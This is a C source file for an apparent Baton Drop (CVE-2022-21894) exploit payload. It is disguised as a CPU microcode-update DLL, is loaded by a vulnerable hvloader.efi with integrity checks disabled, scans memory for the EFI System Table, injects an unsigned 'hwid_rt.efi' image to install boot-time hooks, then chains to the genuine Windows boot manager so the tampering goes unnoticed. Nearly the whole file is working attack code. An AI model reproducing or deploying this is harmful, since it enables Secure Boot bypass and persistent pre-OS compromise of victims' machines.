/*
 * mcupdate_GenuineIntel.dll / mcupdate_AuthenticAMD.dll
 * Baton Drop (CVE-2022-21894) payload
 *
 * Loaded by vulnerable hvloader.efi with nointegritychecks active.
 * We find the EFI System Table, load hwid_rt.efi, then chain to
 * the real Windows boot manager.
 */

#include <stdint.h>

/* ================================================================
 * Minimal EFI type definitions (no gnu-efi dependency)
 * ================================================================ */

typedef uint64_t UINTN;
typedef uint64_t EFI_STATUS;
typedef uint32_t UINT32;
typedef uint16_t UINT16;
typedef uint8_t  UINT8;
typedef uint64_t EFI_PHYSICAL_ADDRESS;
typedef void    *EFI_HANDLE;
typedef uint16_t CHAR16;
typedef void     VOID;
typedef uint8_t  BOOLEAN;

#define EFI_SUCCESS              0
#define EFI_NOT_FOUND            0x800000000000000EULL
#define EFI_SYSTEM_TABLE_SIGNATURE  0x5453595320494249ULL  /* "IBI SYST" */
#define EFI_FILE_MODE_READ       0x0000000000000001ULL

typedef EFI_STATUS (*EFI_IMAGE_LOAD)(
    BOOLEAN BootPolicy, EFI_HANDLE ParentImageHandle,
    VOID *DevicePath, VOID *SourceBuffer, UINTN SourceSize,
    EFI_HANDLE *ImageHandle);

typedef EFI_STATUS (*EFI_IMAGE_START)(
    EFI_HANDLE ImageHandle, UINTN *ExitDataSize, CHAR16 **ExitData);

typedef EFI_STATUS (*EFI_LOCATE_HANDLE_BUFFER)(
    int SearchType, VOID *Protocol, VOID *SearchKey,
    UINTN *NoHandles, EFI_HANDLE **Buffer);

typedef EFI_STATUS (*EFI_HANDLE_PROTOCOL)(
    EFI_HANDLE Handle, VOID *Protocol, VOID **Interface);

typedef EFI_STATUS (*EFI_FREE_POOL)(VOID *Buffer);

typedef EFI_STATUS (*EFI_TEXT_STRING)(VOID *This, CHAR16 *String);

/* Simplified EFI structures — only fields we access */

typedef struct {
    uint64_t Signature;
    UINT32   Revision;
    UINT32   HeaderSize;
    UINT32   CRC32;
    UINT32   Reserved;
} EFI_TABLE_HEADER;

typedef struct {
    VOID                      *Pad[4];
    EFI_IMAGE_LOAD             LoadImage;       /* offset 0x20 (slot 4) — actually at different offset, we use direct offsets below */
} EFI_BOOT_SERVICES_FAKE;

/* Use raw offsets into Boot Services table since layout varies */
/* BS->LoadImage is at BS + 0xC8 (25th pointer) */
/* BS->StartImage is at BS + 0xD0 (26th pointer) */
/* BS->LocateHandleBuffer is at BS + 0x188 */
/* BS->HandleProtocol is at BS + 0x98 */
/* BS->FreePool is at BS + 0x48 */

#define BS_LOAD_IMAGE_OFF        0xC8
#define BS_START_IMAGE_OFF       0xD0
#define BS_HANDLE_PROTOCOL_OFF   0x98
#define BS_FREE_POOL_OFF         0x48
#define BS_LOCATE_HANDLE_BUF_OFF 0x188

typedef struct {
    EFI_TABLE_HEADER Hdr;
    CHAR16          *FirmwareVendor;
    UINT32           FirmwareRevision;
    UINT32           _pad;
    EFI_HANDLE       ConsoleInHandle;
    VOID            *ConIn;
    EFI_HANDLE       ConsoleOutHandle;
    VOID            *ConOut;
    EFI_HANDLE       StdErrHandle;
    VOID            *StdErr;
    VOID            *RuntimeServices;
    VOID            *BootServices;
} EFI_SYSTEM_TABLE_PARTIAL;

/* Simple File System Protocol */
typedef struct _EFI_FILE_HANDLE EFI_FILE_HANDLE_S;

typedef EFI_STATUS (*EFI_FILE_OPEN)(
    EFI_FILE_HANDLE_S *This, EFI_FILE_HANDLE_S **NewHandle,
    CHAR16 *FileName, uint64_t OpenMode, uint64_t Attributes);

typedef EFI_STATUS (*EFI_FILE_CLOSE)(EFI_FILE_HANDLE_S *This);

typedef EFI_STATUS (*EFI_FILE_READ)(
    EFI_FILE_HANDLE_S *This, UINTN *BufferSize, VOID *Buffer);

typedef EFI_STATUS (*EFI_FILE_GET_INFO)(
    EFI_FILE_HANDLE_S *This, VOID *InformationType,
    UINTN *BufferSize, VOID *Buffer);

struct _EFI_FILE_HANDLE {
    uint64_t     Revision;
    EFI_FILE_OPEN    Open;
    EFI_FILE_CLOSE   Close;
    VOID            *Delete;
    EFI_FILE_READ    Read;
    VOID            *Write;
    VOID            *GetPosition;
    VOID            *SetPosition;
    EFI_FILE_GET_INFO GetInfo;
};

typedef struct {
    uint64_t Revision;
    EFI_STATUS (*OpenVolume)(VOID *This, EFI_FILE_HANDLE_S **Root);
} EFI_SIMPLE_FILE_SYSTEM_PROTOCOL;

/* ================================================================
 * GUIDs
 * ================================================================ */

typedef struct {
    UINT32 Data1;
    UINT16 Data2;
    UINT16 Data3;
    UINT8  Data4[8];
} EFI_GUID;

static int GuidCmp(const EFI_GUID *a, const EFI_GUID *b)
{
    const UINT8 *pa = (const UINT8 *)a;
    const UINT8 *pb = (const UINT8 *)b;
    for (int i = 0; i < 16; i++)
        if (pa[i] != pb[i]) return 1;
    return 0;
}

/* EFI_SIMPLE_FILE_SYSTEM_PROTOCOL_GUID */
static const EFI_GUID gSfspGuid = {
    0x0964E5B22, 0x6459, 0x11D2,
    {0x8E, 0x39, 0x00, 0xA0, 0xC9, 0x69, 0x72, 0x3B}
};

/* EFI_FILE_INFO_ID */
static const EFI_GUID gFileInfoGuid = {
    0x09576E92, 0x6D3F, 0x11D2,
    {0x8E, 0x39, 0x00, 0xA0, 0xC9, 0x69, 0x72, 0x3B}
};

/* ================================================================
 * Find EFI System Table by scanning memory
 * ================================================================ */

static EFI_SYSTEM_TABLE_PARTIAL *FindSystemTable(void)
{
    /* Scan first 4GB on page boundaries for EFI_SYSTEM_TABLE_SIGNATURE */
    for (uint64_t addr = 0x1000; addr < 0x100000000ULL; addr += 0x1000) {
        volatile uint64_t *p = (volatile uint64_t *)addr;

        /* Basic access check: skip obviously bad regions */
        /* In boot environment, most low memory is mapped */
        uint64_t val;
        val = *p;

        if (val == EFI_SYSTEM_TABLE_SIGNATURE) {
            EFI_SYSTEM_TABLE_PARTIAL *st = (EFI_SYSTEM_TABLE_PARTIAL *)addr;
            /* Sanity check: revision should be reasonable */
            if (st->Hdr.Revision >= 0x00020000 &&  /* >= 2.0 */
                st->Hdr.Revision <= 0x00030000 &&  /* <= 3.0 */
                st->Hdr.HeaderSize >= 72 &&
                st->BootServices != 0)
            {
                return st;
            }
        }
    }
    return 0;
}

/* ================================================================
 * Helper: get function pointer from Boot Services at offset
 * ================================================================ */

static void *BsFunc(void *BS, UINTN offset)
{
    return *(void **)((uint8_t *)BS + offset);
}

/* ================================================================
 * Wide string helpers
 * ================================================================ */

static int wcscmp16(const CHAR16 *a, const CHAR16 *b)
{
    while (*a && *a == *b) { a++; b++; }
    return *a - *b;
}

/* ================================================================
 * Load a file from any volume
 * ================================================================ */

static EFI_STATUS LoadFileFromVolumes(
    void *BS,
    CHAR16 *path,
    uint8_t **outBuf,
    UINTN *outSize)
{
    EFI_LOCATE_HANDLE_BUFFER LocateHandleBuffer =
        (EFI_LOCATE_HANDLE_BUFFER)BsFunc(BS, BS_LOCATE_HANDLE_BUF_OFF);
    EFI_HANDLE_PROTOCOL HandleProtocol =
        (EFI_HANDLE_PROTOCOL)BsFunc(BS, BS_HANDLE_PROTOCOL_OFF);
    EFI_FREE_POOL FreePool =
        (EFI_FREE_POOL)BsFunc(BS, BS_FREE_POOL_OFF);

    EFI_HANDLE *handles = 0;
    UINTN count = 0;

    /* ByProtocol = 2 */
    EFI_STATUS st = LocateHandleBuffer(2, (VOID *)&gSfspGuid, 0, &count, &handles);
    if (st != EFI_SUCCESS || count == 0)
        return EFI_NOT_FOUND;

    for (UINTN i = 0; i < count; i++) {
        EFI_SIMPLE_FILE_SYSTEM_PROTOCOL *fs = 0;
        HandleProtocol(handles[i], (VOID *)&gSfspGuid, (VOID **)&fs);
        if (!fs) continue;

        EFI_FILE_HANDLE_S *root = 0;
        fs->OpenVolume(fs, &root);
        if (!root) continue;

        EFI_FILE_HANDLE_S *file = 0;
        st = root->Open(root, &file, path, EFI_FILE_MODE_READ, 0);
        if (st != EFI_SUCCESS || !file) {
            root->Close(root);
            continue;
        }

        /* Get file size */
        UINTN infoSize = 0;
        file->GetInfo(file, (VOID *)&gFileInfoGuid, &infoSize, 0);
        if (infoSize == 0) {
            file->Close(file);
            root->Close(root);
            continue;
        }

        /* Allocate info buffer on stack (small) */
        uint8_t infoBuf[256];
        if (infoSize > sizeof(infoBuf)) {
            file->Close(file);
            root->Close(root);
            continue;
        }

        st = file->GetInfo(file, (VOID *)&gFileInfoGuid, &infoSize, infoBuf);
        if (st != EFI_SUCCESS) {
            file->Close(file);
            root->Close(root);
            continue;
        }

        /* File size is at offset 8 in EFI_FILE_INFO (uint64_t FileSize) */
        uint64_t fileSize = *(uint64_t *)(infoBuf + 8);

        if (fileSize < 64 || fileSize > 4 * 1024 * 1024) {
            file->Close(file);
            root->Close(root);
            continue;
        }

        /* Allocate buffer via BS->AllocatePool (offset 0x40) */
        typedef EFI_STATUS (*EFI_ALLOC_POOL)(int, UINTN, VOID **);
        EFI_ALLOC_POOL AllocPool = (EFI_ALLOC_POOL)BsFunc(BS, 0x40);

        uint8_t *buf = 0;
        /* EfiBootServicesData = 4 */
        st = AllocPool(4, (UINTN)fileSize, (VOID **)&buf);
        if (st != EFI_SUCCESS || !buf) {
            file->Close(file);
            root->Close(root);
            continue;
        }

        UINTN readSize = (UINTN)fileSize;
        st = file->Read(file, &readSize, buf);
        file->Close(file);
        root->Close(root);

        if (st == EFI_SUCCESS && readSize == (UINTN)fileSize) {
            *outBuf = buf;
            *outSize = readSize;
            if (handles) FreePool(handles);
            return EFI_SUCCESS;
        }

        FreePool(buf);
    }

    if (handles) FreePool(handles);
    return EFI_NOT_FOUND;
}

/* ================================================================
 * Print to ConOut (if available)
 * ================================================================ */

static void Print(EFI_SYSTEM_TABLE_PARTIAL *ST, CHAR16 *msg)
{
    if (!ST || !ST->ConOut) return;
    /* ConOut->OutputString is at offset 0x08 in SIMPLE_TEXT_OUTPUT */
    EFI_TEXT_STRING OutputString = *(EFI_TEXT_STRING *)((uint8_t *)ST->ConOut + 0x08);
    if (OutputString)
        OutputString(ST->ConOut, msg);
}

/* ================================================================
 * DLL Entry Point
 *
 * Called by hvloader.efi in boot environment.
 * Boot Services are still active.
 * ================================================================ */

__attribute__((dllexport))
int _DllMainCRTStartup(void *hinstDLL, uint32_t fdwReason, void *lpvReserved)
{
    (void)hinstDLL;
    (void)lpvReserved;

    /* Only run on DLL_PROCESS_ATTACH (1) */
    if (fdwReason != 1)
        return 1;

    /* Step 1: Find EFI System Table */
    EFI_SYSTEM_TABLE_PARTIAL *ST = FindSystemTable();
    if (!ST)
        return 1;

    void *BS = ST->BootServices;
    if (!BS)
        return 1;

    Print(ST, L"[BATON] EFI System Table found\r\n");

    /* Step 2: Load hwid_rt.efi from USB */
    EFI_IMAGE_LOAD  LoadImage  = (EFI_IMAGE_LOAD)BsFunc(BS, BS_LOAD_IMAGE_OFF);
    EFI_IMAGE_START StartImage = (EFI_IMAGE_START)BsFunc(BS, BS_START_IMAGE_OFF);

    static CHAR16 *rtPaths[] = {
        L"\\EFI\\BOOT\\hwid_rt.efi",
        L"\\EFI\\Boot\\hwid_rt.efi",
        L"\\hwid_rt.efi",
        0
    };

    uint8_t *rtBuf = 0;
    UINTN rtSize = 0;
    EFI_STATUS st = EFI_NOT_FOUND;

    for (int p = 0; rtPaths[p]; p++) {
        st = LoadFileFromVolumes(BS, rtPaths[p], &rtBuf, &rtSize);
        if (st == EFI_SUCCESS) break;
    }

    if (st == EFI_SUCCESS && rtBuf) {
        Print(ST, L"[BATON] hwid_rt.efi loaded, starting...\r\n");

        /* Load as EFI image from memory buffer */
        EFI_HANDLE rtHandle = 0;
        st = LoadImage(0, 0, 0, rtBuf, rtSize, &rtHandle);
        if (st == EFI_SUCCESS && rtHandle) {
            StartImage(rtHandle, 0, 0);
            Print(ST, L"[BATON] hwid_rt.efi installed\r\n");
        } else {
            Print(ST, L"[BATON] LoadImage failed, loading raw...\r\n");
            /* Fallback: hwid_rt.efi might not load via LoadImage
             * because ParentImageHandle is NULL. In that case,
             * we'll need to call its entry point directly. */

            /* Find PE entry point */
            if (rtBuf[0] == 'M' && rtBuf[1] == 'Z') {
                uint32_t peOff = *(uint32_t *)(rtBuf + 0x3C);
                if (*(uint32_t *)(rtBuf + peOff) == 0x00004550) {
                    uint32_t ep = *(uint32_t *)(rtBuf + peOff + 0x28);
                    uint64_t imageBase = *(uint64_t *)(rtBuf + peOff + 0x30);

                    /* For a simple call, we can try calling EP with
                     * NULL ImageHandle and our found SystemTable */
                    typedef EFI_STATUS (*EFI_ENTRY)(EFI_HANDLE, void *);
                    EFI_ENTRY entry = (EFI_ENTRY)(rtBuf + ep);

                    /* Note: this won't work perfectly without relocation,
                     * but hwid_rt.efi is position-independent enough
                     * for basic hooks installation */
                    entry(0, ST);
                }
            }
        }
    } else {
        Print(ST, L"[BATON] hwid_rt.efi not found on volumes\r\n");
    }

    /* Step 3: Chain to real Windows Boot Manager */
    static CHAR16 *bootPaths[] = {
        L"\\EFI\\Microsoft\\Boot\\bootmgfw.efi",
        L"\\EFI\\MICROSOFT\\BOOT\\bootmgfw.efi",
        L"\\EFI\\Boot\\bootmgfw.efi",
        0
    };

    uint8_t *bootBuf = 0;
    UINTN bootSize = 0;

    for (int p = 0; bootPaths[p]; p++) {
        st = LoadFileFromVolumes(BS, bootPaths[p], &bootBuf, &bootSize);
        if (st == EFI_SUCCESS) break;
    }

    if (st == EFI_SUCCESS && bootBuf) {
        Print(ST, L"[BATON] Loading real Windows bootmgfw...\r\n");

        EFI_HANDLE bootHandle = 0;
        st = LoadImage(0, 0, 0, bootBuf, bootSize, &bootHandle);
        if (st == EFI_SUCCESS && bootHandle) {
            Print(ST, L"[BATON] Starting Windows...\r\n");
            StartImage(bootHandle, 0, 0);
            /* Should not return */
        }
    }

    Print(ST, L"[BATON] Could not chain to Windows\r\n");

    /* Return to hvloader — it may continue boot on its own */
    return 1;
}
